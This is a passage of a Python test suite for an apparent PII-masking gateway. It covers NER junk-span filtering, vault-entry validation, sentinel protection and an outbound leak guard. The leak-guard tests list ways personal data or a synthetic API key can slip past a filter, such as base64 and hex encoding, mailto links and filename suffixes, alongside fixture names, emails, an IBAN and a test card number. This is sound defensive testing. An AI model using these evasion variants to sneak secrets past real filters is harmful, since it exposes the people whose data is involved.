                "ORG" if i % 2 == 0 else "PERSON",
            )

        urls = "\n".join(
            f"- Link {i}: https://example.com/docs/page-{i}?tab=overview&ref=note%20{i}"
            for i in range(25)
        )
        note = (
            "# Weekly Architecture Summary\n\n"
            "This note documents benign engineering milestones without raw secrets.\n\n"
            f"{urls}\n\n"
            "All checks green.\n"
        )

        # Warm the cached base index once, then verify mask() + verify_no_outbound_leaks()
        # completes well under 0.5s with zero re.compile storm.
        session.mask(note)

        with mock.patch("re.compile", wraps=re.compile) as mock_compile:
            t0 = time.perf_counter()
            res = session.mask(note)
            session.verify_no_outbound_leaks(res.masked_text, res.spans)
            elapsed = time.perf_counter() - t0
            compile_calls = mock_compile.call_count

        self.assertLess(
            elapsed,
            0.5,
            f"mask() + verify_no_outbound_leaks() with 3,000 vault entries + 25 URLs took {elapsed:.3f}s (>= 0.5s)",
        )
        self.assertLess(
            compile_calls,
            50,
            f"Unexpected re.compile storm ({compile_calls} calls) during 3,000-entry mask + leak check",
        )

        # Verify an actual encoded vaulted PII hit in the same 25-URL note is still caught fast.
        b64_hit = base64.b64encode(b"EntityName1500 Corp").decode("ascii")
        note_with_hit = f"{note}\nEncoded ref: {b64_hit}\n"
        with mock.patch("re.compile", wraps=re.compile) as mock_compile_hit:
            t1 = time.perf_counter()
            res_hit = session.mask(note_with_hit)
            session.verify_no_outbound_leaks(res_hit.masked_text, res_hit.spans)
            elapsed_hit = time.perf_counter() - t1
            compile_calls_hit = mock_compile_hit.call_count

        self.assertNotIn(b64_hit, res_hit.masked_text)
        self.assertLess(elapsed_hit, 0.5)
        self.assertLess(compile_calls_hit, 50)


class MlNerHygieneAndVaultGuardTests(unittest.TestCase):
    """Regression suite for ML NER junk-span hygiene, NUL sentinel protection, vault gate, and leak-guard parity."""

    def test_newmean_rejects_junk_spans_and_preserves_real_pii(self) -> None:
        from gateway.core.airlock import NewmeanPiiSpanDetector

        synth_secret = "tok" + "_syntheticMlHygiene998877"
        sample = (
            "YAML: [a, b] & <tag> - + . 2 98 B 12 269p -10m06s 14th 0 10 1440 jpg "
            "------------------------ sample-cloud-storage-guide-slug 2026-12-06\n"
            "Schedule: calendar 10:00 :00 18 at Background declined office "
            "sample-guide-slug-2026-12-06 article at example.com/page\n"
            "Words: agreed above outside otherwise sampleword adapters status online hello j "
            "foo-bar-baz Alpha-Beta-Gamma-Delta\n"
            "Lines: item\n\n58 and - Example St 17\n- Sample Cafe\n"
            "Tabs: +31\t6\t99887766 and Pieter\tvan Dijk\n"
            "Sentinels: \x00WL_0\x00 and \x00001\x00\n"
            "Placeholders: <<PERSON_abc123_1001>>_foo foo_[SECRET_REDACTED] $<<AMOUNT_abc123_1001>>\n"
            "Links: https://example.com/docs/Amsterdam/Pieter and Avatar.png and docs/README.md\n"
            "Code: `Pieter van Dijk`\n```python\nname = 'Amsterdam'\n```\n"
            f"Real:  Pieter van Dijk  in Amsterdam for Acme BV, email alice@example.com, "
            f"phone +31 6 12345678, IBAN NL91ABNA0417164300, secret {synth_secret}, "
            "compounds Van-der-Berg, van-der-Berg, Anne-Marie-Claire, "
            "weak password calendar 12345.\n"
        )

        class _HostileNewmeanRedactor:
            def detect(self, text: str) -> list[dict[str, Any]]:
                hits: list[dict[str, Any]] = []
                junk_targets = (
                    (",", "PERSON"),
                    ("-", "PERSON"),
                    ("+", "PERSON"),
                    ("\x00", "PERSON"),
                    ("\x00WL_0\x00", "PERSON"),
                    ("WL_0", "PERSON"),
                    ("001", "PERSON"),
                    ("j", "PERSON"),
                    ("agreed", "PERSON"),
                    ("above", "PERSON"),
                    ("outside", "PERSON"),
                    ("otherwise", "PERSON"),
                    ("sampleword", "PERSON"),
                    ("foo-bar-baz", "PERSON"),
                    ("Alpha-Beta-Gamma-Delta", "PERSON"),
                    ("Pieter\tvan Dijk", "PERSON"),
                    ("+31\t6\t99887766", "PHONE"),
                    ("<<PERSON_abc123_1001>>_foo", "PERSON"),
                    ("foo_[SECRET_REDACTED]", "ORG"),
                    ("$<<AMOUNT_abc123_1001>>", "AMOUNT"),
                    ("&", "ORG"),
                    ("adapters", "ORG"),
                    (".", "LOC"),
                    ("<", "LOC"),
                    ("]", "LOC"),
                    ("2", "LOC"),
                    ("98", "LOC"),
                    ("B", "LOC"),
                    ("12", "LOC"),
                    ("269p", "LOC"),
                    ("-10m06s", "LOC"),
                    ("14th", "LOC"),
                    ("item\n\n58", "LOC"),
                    ("- Example St 17\n- Sample Cafe", "LOC"),
                    ("adapters", "LOC"),
                    ("sample-cloud-storage-guide-slug", "LOC"),
                    ("[", "PHONE"),
                    ("0", "PHONE"),
                    ("10", "PHONE"),
                    ("1440", "PHONE"),
                    ("jpg", "PHONE"),
                    ("------------------------", "PHONE"),
                    ("sample-cloud-storage-guide-slug", "PHONE"),
                    ("2026-12-06", "PHONE"),
                    ("calendar", "EMAIL"),
                    ("10:00", "EMAIL"),
                    (":00", "EMAIL"),
                    ("18", "EMAIL"),
                    ("at", "EMAIL"),
                    ("Background", "EMAIL"),
                    ("declined", "EMAIL"),
                    ("office", "EMAIL"),
                    ("article at example.com/page", "EMAIL"),
                    ("sample-guide-slug-2026-12-06", "EMAIL"),
                    ("password", "SECRET"),
                    ("calendar", "SECRET"),
                    ("12345", "SECRET"),
                    ("Avatar", "PERSON"),
                    ("Avatar.png", "ORG"),
                    ("README", "ORG"),
                    ("docs/README.md", "LOC"),
                )
                for needle, lbl in junk_targets:
                    idx = text.find(needle)
                    if idx >= 0:
                        hits.append({"start": idx, "end": idx + len(needle), "label": lbl, "score": 0.99})

                # Mid-word splits inside "status", "online", "hello"
                for container, sub, lbl in (
                    ("status", "at", "EMAIL"),
                    ("online", "nl", "LOC"),
                    ("hello", "ll", "PERSON"),
                ):
                    c_idx = text.index(container)
                    s_off = container.index(sub)
                    hits.append({
                        "start": c_idx + s_off,
                        "end": c_idx + s_off + len(sub),
                        "label": lbl,
                        "score": 0.98,
                    })

                # URL-embedded PERSON/LOC spans
                url_start = text.index("https://example.com/docs/Amsterdam/Pieter")
                for sub, lbl in (("Amsterdam", "LOC"), ("Pieter", "PERSON")):
                    off = text.index(sub, url_start)
                    hits.append({"start": off, "end": off + len(sub), "label": lbl, "score": 0.97})

                # Code-embedded PERSON/LOC spans (inline backtick + fenced block)
                bt_idx = text.index("`Pieter van Dijk`") + 1
                hits.append({"start": bt_idx, "end": bt_idx + len("Pieter van Dijk"), "label": "PERSON", "score": 0.97})
                fc_idx = text.index("name = 'Amsterdam'") + len("name = '")
                hits.append({"start": fc_idx, "end": fc_idx + len("Amsterdam"), "label": "LOC", "score": 0.97})

                # Real PII spans (including padded whitespace around Pieter van Dijk and 2-hyphen names)
                real_start = text.index("Real:")
                padded_idx = text.index(" Pieter van Dijk ", real_start)
                hits.append({
                    "start": padded_idx,
                    "end": padded_idx + len(" Pieter van Dijk "),
                    "label": "PERSON",
                    "score": 0.96,
                })
                for needle, lbl in (
                    ("Amsterdam", "ADDRESS"),
                    ("Acme BV", "ORG"),
                    ("alice@example.com", "EMAIL"),
                    ("+31 6 12345678", "PHONE"),
                    ("NL91ABNA0417164300", "FINANCIAL"),
                    (synth_secret, "SECRET"),
                    ("Van-der-Berg", "PERSON"),
                    ("van-der-Berg", "PERSON"),
                    ("Anne-Marie-Claire", "PERSON"),
                ):
                    idx = text.index(needle, real_start)
                    hits.append({"start": idx, "end": idx + len(needle), "label": lbl, "score": 0.96})
                return hits

        det = NewmeanPiiSpanDetector(redactor=_HostileNewmeanRedactor())
        spans = det.detect(sample, preserve_code_syntax=True)
        got = {(sp.text, sp.label) for sp in spans}
        expected = {
            ("Pieter van Dijk", "PERSON"),
            ("Van-der-Berg", "PERSON"),
            ("van-der-Berg", "PERSON"),
            ("Anne-Marie-Claire", "PERSON"),
            ("Amsterdam", "LOC"),
            ("Acme BV", "ORG"),
            ("alice@example.com", "EMAIL"),
            ("+31 6 12345678", "PHONE"),
            ("NL91ABNA0417164300", "IBAN"),
            (synth_secret, "SECRET"),
        }
        self.assertEqual(got, expected)
        for sp in spans:
            self.assertEqual(sample[sp.start : sp.end], sp.text)

    def test_gliner_applies_shared_ml_hygiene_and_nul_sentinel_guards(self) -> None:
        sample = (
            "Noise: , . [ ] \x00WL_0\x00 calendar 1440 jpg sample-cloud-storage-slug "
            "item\n\n58 98 adapters agreed foo-bar-baz Alpha-Beta-Gamma-Delta "
            "Pieter\tvan Dijk +31\t6\t99887766 "
            "<<PERSON_abc123_1001>>_foo foo_[SECRET_REDACTED] $<<AMOUNT_abc123_1001>> "
            "https://example.com/Amsterdam/profile "
            "badIban NL00ABNA0417164300 badCard 4111 1111 1111 1112.\n"
            "Real: Pieter van Dijk, Van-der-Berg, van-der-Berg, Anne-Marie-Claire in Amsterdam at Acme BV, "
            "alice@example.com, +31 6 12345678, NL91ABNA0417164300, 4111 1111 1111 1111.\n"
        )

        class _HostileGlinerModel:
            def predict_entities(self, text: str, labels: list[str], threshold: float = 0.45) -> list[dict[str, Any]]:
                preds: list[dict[str, Any]] = []
                junk = (
                    (",", "person"),
                    (".", "location"),
                    ("[", "phone number"),
                    ("\x00WL_0\x00", "person"),
                    ("WL_0", "person"),
                    ("calendar", "email"),
                    ("1440", "phone number"),
                    ("jpg", "phone number"),
                    ("sample-cloud-storage-slug", "phone number"),
                    ("item\n\n58", "location"),
                    ("98", "location"),
                    ("adapters", "organization"),
                    ("agreed", "person"),
                    ("foo-bar-baz", "person"),
                    ("Alpha-Beta-Gamma-Delta", "person"),
                    ("Pieter\tvan Dijk", "person"),
                    ("+31\t6\t99887766", "phone number"),
                    ("<<PERSON_abc123_1001>>_foo", "person"),
                    ("foo_[SECRET_REDACTED]", "organization"),
                    ("$<<AMOUNT_abc123_1001>>", "monetary amount"),
                    ("NL00ABNA0417164300", "iban"),
                    ("4111 1111 1111 1112", "credit card"),
                )
                for needle, lbl in junk:
                    idx = text.find(needle)
                    if idx >= 0:
                        preds.append({"start": idx, "end": idx + len(needle), "label": lbl, "score": 0.95})
                url_loc = text.index("Amsterdam", text.index("https://"))
                preds.append({"start": url_loc, "end": url_loc + len("Amsterdam"), "label": "location", "score": 0.95})

                real_start = text.index("Real:")
                for needle, lbl in (
                    ("Pieter van Dijk", "person"),
                    ("Van-der-Berg", "person"),
                    ("van-der-Berg", "person"),
                    ("Anne-Marie-Claire", "person"),
                    ("Amsterdam", "location"),
                    ("Acme BV", "organization"),
                    ("alice@example.com", "email"),
                    ("+31 6 12345678", "phone number"),
                    ("NL91ABNA0417164300", "iban"),
                    ("4111 1111 1111 1111", "credit card"),
                ):
                    idx = text.index(needle, real_start)
                    preds.append({"start": idx, "end": idx + len(needle), "label": lbl, "score": 0.95})
                return preds

        det = GlinerSpanDetector(model=_HostileGlinerModel())
        got = {(sp.text, sp.label) for sp in det.detect(sample)}
        self.assertEqual(
            got,
            {
                ("Pieter van Dijk", "PERSON"),
                ("Van-der-Berg", "PERSON"),
                ("van-der-Berg", "PERSON"),
                ("Anne-Marie-Claire", "PERSON"),
                ("Amsterdam", "LOC"),
                ("Acme BV", "ORG"),
                ("alice@example.com", "EMAIL"),
                ("+31 6 12345678", "PHONE"),
                ("NL91ABNA0417164300", "IBAN"),
                ("4111 1111 1111 1111", "CARD"),
            },
        )

    def test_is_valid_vault_entry_and_poisoned_vault_propagation_blocked(self) -> None:
        import base64
        from gateway.core.airlock import EntitySpan, is_valid_vault_entry

        b64_email = base64.b64encode(b"alice@example.com").decode("ascii")
        b64_cal_eid = base64.urlsafe_b64encode(b"20261206T100000Z alice@example.com").decode("ascii").rstrip("=")
        hex_email = b"alice@example.com".hex()

        for val, lbl in (
            ("Pieter van Dijk", "PERSON"),
            ("Pieter\tvan Dijk", "PERSON"),
            ("Van-der-Berg", "PERSON"),
            ("van-der-Berg", "PERSON"),
            ("Anne-Marie-Claire", "PERSON"),
            ("pieter", "PERSON"),
            ("Amsterdam", "LOC"),
            ("1012AB", "LOC"),
            ("1012 AB", "LOC"),
            ("Acme BV", "ORG"),
            ("Acme\tParcel BV", "ORG"),
            ("alice@example.com", "EMAIL"),
            (b64_email, "EMAIL"),
            (b64_cal_eid, "EMAIL"),
            (hex_email, "EMAIL"),
            ("+31 6 12345678", "PHONE"),
            ("+31\t6\t12345678", "PHONE"),
            ("06\t12345678", "PHONE"),
            ("06-12345678", "PHONE"),
            ("NL91\tABNA\t0417\t1643\t00", "IBAN"),
            ("2026", "DATE"),
            ("$0", "AMOUNT"),
        ):
            self.assertTrue(is_valid_vault_entry(val, lbl), f"Expected valid vault entry: ({val!r}, {lbl!r})")

        for val, lbl in (
            ("", "PERSON"),
            (",", "PERSON"),
            ("-", "PERSON"),
            ("+", "PERSON"),
            ("\x00", "PERSON"),
            ("j", "PERSON"),
            ("line1\nline2", "PERSON"),
            ("WL_0", "PERSON"),
            ("000", "PERSON"),
            ("001", "PERSON"),
            ("12", "PERSON"),
            ("agreed", "PERSON"),
            ("foo-bar-baz", "PERSON"),
            ("Alpha-Beta-Gamma-Delta", "PERSON"),
            ("<tag>", "PERSON"),
            ("&", "ORG"),
            ("adapters", "ORG"),
            ("concept", "ORG"),
            ("98", "ORG"),
            ("14th", "ORG"),
            (".", "LOC"),
            ("B", "LOC"),
            ("98", "LOC"),
            ("12", "LOC"),
            ("14th", "LOC"),
            ("-10m06s", "LOC"),
            ("269p", "LOC"),
            ("basis", "LOC"),
            ("item\n\n58", "LOC"),
            ("[", "PHONE"),
            ("0", "PHONE"),
            ("10", "PHONE"),
            ("1440", "PHONE"),
            ("123456", "PHONE"),
            ("2026-12-06", "PHONE"),
            ("jpg", "PHONE"),
            ("------------------------", "PHONE"),
            ("sample-cloud-storage-guide-slug", "PHONE"),
            ("calendar", "EMAIL"),
            ("10:00", "EMAIL"),
            (":00", "EMAIL"),
            ("18", "EMAIL"),
            ("at", "EMAIL"),
            ("nl", "EMAIL"),
            ("Background", "EMAIL"),
            ("declined", "EMAIL"),
            ("office", "EMAIL"),
            ("weekly", "EMAIL"),
            ("AuthenticationError", "EMAIL"),
            ("sample-guide-slug-2026-12-06", "EMAIL"),
            ("VVVV============", "EMAIL"),
            ("VVVV============", "PHONE"),
            ("VVVV============", "PERSON"),
        ):
            self.assertFalse(is_valid_vault_entry(val, lbl), f"Expected invalid vault entry: ({val!r}, {lbl!r})")

        # Simulate a legacy poisoned SessionVault loaded from disk.
        sess = AirlockSession("sess-legacy-poisoned")
        sess.vault.get_or_create(",", "PERSON")
        sess.vault.get_or_create("-", "PERSON")
        sess.vault.get_or_create("\x00", "PERSON")
        sess.vault.get_or_create("WL_0", "PERSON")
        sess.vault.get_or_create("000", "PERSON")
        sess.vault.get_or_create("agreed", "PERSON")
        sess.vault.get_or_create("adapters", "ORG")
        sess.vault.get_or_create("98", "LOC")
        sess.vault.get_or_create("14th", "LOC")
        sess.vault.get_or_create("2026-12-06", "PHONE")
        sess.vault.get_or_create("calendar", "EMAIL")
        sess.vault.get_or_create("[", "PHONE")
        sess.vault.get_or_create("item\n\n58", "LOC")
        tok_person = sess.vault.get_or_create("Pieter van Dijk", "PERSON")
        tok_email = sess.vault.get_or_create("alice@example.com", "EMAIL")

        prompt = (
            "Check your calendar and calendars, [items], - dashes, and commas, "
            "agreed adapters 98 14th 2026-12-06 \x00WL_0\x00 \x00000\x00 "
            "with Pieter van Dijk (alice@example.com)."
        )
        res = sess.mask(prompt)
        # Poisoned entries MUST NOT propagate, split NUL sentinels, or trigger 403 leak-guard deadlock.
        self.assertIn("calendar and calendars", res.masked_text)
        self.assertIn("[items], - dashes, and commas,", res.masked_text)
        self.assertIn("agreed adapters 98 14th", res.masked_text)
        self.assertIn("\x00WL_0\x00 \x00000\x00", res.masked_text)
        # Legitimate vaulted entries MUST still propagate cleanly.
        self.assertIn(tok_person, res.masked_text)
        self.assertIn(tok_email, res.masked_text)
        self.assertNotIn("Pieter van Dijk", res.masked_text)
        self.assertNotIn("alice@example.com", res.masked_text)

        # NUL sentinels MUST also be protected from vault lookup, same-turn propagation, and known_entities!
        sess_sent = AirlockSession("sess-sentinel-protect")
        tok_sentinel_name = sess_sent.vault.get_or_create("Pieter van Dijk", "PERSON")
        res_sent = sess_sent.mask(
            "Keep \x00WL_0\x00 and \x00000\x00 intact, mask Pieter van Dijk.",
            known_entities={"WL_0": "PERSON", "000": "PERSON", "Pieter van Dijk": "PERSON"},
        )
        self.assertIn("\x00WL_0\x00", res_sent.masked_text)
        self.assertIn("\x00000\x00", res_sent.masked_text)
        self.assertIn(f"mask {tok_sentinel_name}.", res_sent.masked_text)
        # Direct vault-lookup check: even a valid vaulted entity inside \x00...\x00 MUST NOT split the sentinel.
        vault_hits = sess_sent._find_known_vault_spans("Keep \x00Pieter van Dijk\x00 intact, mask Pieter van Dijk.")
        self.assertEqual(len(vault_hits), 1)
        self.assertGreater(vault_hits[0].start, len("Keep \x00Pieter van Dijk\x00"))

        # Even a rogue custom detector returning junk MUST NOT store invalid entries in the vault.
        class _RogueDetector:
            def detect(self, text: str, **kwargs: Any) -> list[EntitySpan]:
                return [
                    EntitySpan(start=text.index(","), end=text.index(",") + 1, label="PERSON", text=",", source="custom"),
                    EntitySpan(
                        start=text.index("calendar"),
                        end=text.index("calendar") + len("calendar"),
                        label="EMAIL",
                        text="calendar",
                        source="custom",
                    ),
                ]

        sess_rogue = AirlockSession("sess-rogue-det", detector=_RogueDetector())  # type: ignore[arg-type]
        res_rogue = sess_rogue.mask("Check calendar, and calendars.")
        self.assertEqual(res_rogue.masked_text, "Check calendar, and calendars.")
        self.assertEqual(sess_rogue.vault.size, 0)

    def test_deterministic_tab_separated_pii_and_non_ml_fail_closed_redaction(self) -> None:
        sess = AirlockSession("sess-tab-deterministic")
        turn1_text = (
            "Call +31\t6\t12345678 or 06\t12345678.\n"
            "Patient: Pieter\tvan Dijk arrived.\n"
            "Company: Acme\tParcel BV signed.\n"
            "Client: North\tHarbor BV signed.\n"
            "IBAN NL91\tABNA\t0417\t1643\t00 paid.\n"
        )
        res1 = sess.mask(turn1_text)
        for literal in (
            "+31\t6\t12345678",
            "06\t12345678",
            "Pieter\tvan Dijk",
            "Acme\tParcel BV",
            "NL91\tABNA\t0417\t1643\t00",
        ):
            self.assertNotIn(literal, res1.masked_text, f"Tab-separated literal leaked on turn 1: {literal!r}")
            self.assertIn(literal, sess.vault.real_to_mask, f"Tab-separated literal missing from vault: {literal!r}")
        self.assertNotIn("North\tHarbor", res1.masked_text)
        self.assertEqual(sess.vault.real_to_label.get("Acme\tParcel BV"), "ORG")
        self.assertEqual(sess.vault.real_to_label.get("Pieter\tvan Dijk"), "PERSON")
        self.assertEqual(sess.vault.real_to_label.get("+31\t6\t12345678"), "PHONE")
        self.assertEqual(sess.vault.real_to_label.get("06\t12345678"), "PHONE")
        self.assertEqual(sess.vault.real_to_label.get("NL91\tABNA\t0417\t1643\t00"), "IBAN")
        self.assertEqual(sess.rehydrate(res1.masked_text), turn1_text)

        # Turn 2: exact same tab-separated values MUST reuse identical vault tokens and rehydrate cleanly.
        turn2_text = (
            "Follow-up: Pieter\tvan Dijk at Acme\tParcel BV, "
            "phones +31\t6\t12345678 / 06\t12345678, account NL91\tABNA\t0417\t1643\t00."
        )
        res2 = sess.mask(turn2_text)
        for literal, tok in (
            ("+31\t6\t12345678", sess.vault.real_to_mask["+31\t6\t12345678"]),
            ("06\t12345678", sess.vault.real_to_mask["06\t12345678"]),
            ("Pieter\tvan Dijk", sess.vault.real_to_mask["Pieter\tvan Dijk"]),
            ("Acme\tParcel BV", sess.vault.real_to_mask["Acme\tParcel BV"]),
            ("NL91\tABNA\t0417\t1643\t00", sess.vault.real_to_mask["NL91\tABNA\t0417\t1643\t00"]),
        ):
            self.assertNotIn(literal, res2.masked_text)
            self.assertIn(tok, res2.masked_text)
        self.assertEqual(sess.rehydrate(res2.masked_text), turn2_text)

        # Non-ML / deterministic span that cannot enter vault (e.g. newline or digits in known_entity PERSON)
        # MUST fail closed as permanent [LABEL_REDACTED] instead of dropping to plaintext or polluting vault.
        sess_fc = AirlockSession("sess-non-ml-fail-closed")
        res_fc = sess_fc.mask(
            "Sensitive multiline value line1\nline2 and code WL_0 here.",
            known_entities={"line1\nline2": "PERSON", "WL_0": "PERSON"},
        )
        self.assertNotIn("line1\nline2", res_fc.masked_text)
        self.assertNotIn("WL_0", res_fc.masked_text)
        self.assertEqual(res_fc.masked_text.count("[PERSON_REDACTED]"), 2)
        self.assertEqual(res_fc.permanent_counts.get("PERSON"), 2)
        self.assertEqual(sess_fc.vault.size, 0)

    def test_verify_no_outbound_leaks_email_boundary_parity_and_real_leaks_fail_closed(self) -> None:
        import base64
        from gateway.core.airlock import EntitySpan

        sess = AirlockSession("sess-leak-boundary")
        # 1. Word-bounded legacy non-@ EMAIL span ("calendar") must NOT false-trigger on "calendars".
        cal_span = EntitySpan(start=0, end=8, label="EMAIL", text="calendar", source="session_vault")
        sess.verify_no_outbound_leaks("Check your calendars tomorrow.", [cal_span])
        # Standalone survival of "calendar" STILL fails closed.
        with self.assertRaises(AirlockSecurityError):
            sess.verify_no_outbound_leaks("Check your calendar tomorrow.", [cal_span])

        # 2. Real surviving EMAIL (including filename/hyphen suffix bypasses), superstring EMAIL,
        #    SECRET, IBAN, and Base64-encoded EMAIL MUST all fail closed!
        real_email = "alice@example.com"
        real_email_span = EntitySpan(start=0, end=len(real_email), label="EMAIL", text=real_email, source="redactor")
        for leaked_payload in (
            f"Contact {real_email} today.",
            f"Link mailto:{real_email} here.",
            f"Superstring x.{real_email} here.",
            f"Filename {real_email}.md here.",
            f"Filename {real_email}.py here.",
            f"Suffix {real_email}-note here.",
            f"Suffix {real_email}-2026 here.",
        ):
            with self.assertRaises(AirlockSecurityError, msg=f"Must block surviving email: {leaked_payload}"):
                sess.verify_no_outbound_leaks(leaked_payload, [real_email_span])

        synth_key = "sk" + "-proj-" + "LeakGuardRealKey1234567890"
        with self.assertRaises(AirlockSecurityError):
            sess.verify_no_outbound_leaks(f"Key: {synth_key}")

        with self.assertRaises(AirlockSecurityError):
            sess.verify_no_outbound_leaks("IBAN: NL91ABNA0417164300")

        sess.vault.get_or_create(real_email, "EMAIL")
        b64_email = base64.b64encode(real_email.encode("utf-8")).decode("ascii")
        with self.assertRaises(AirlockSecurityError):
            sess.verify_no_outbound_leaks(f"Encoded email token: {b64_email}")


if __name__ == "__main__":
    unittest.main()
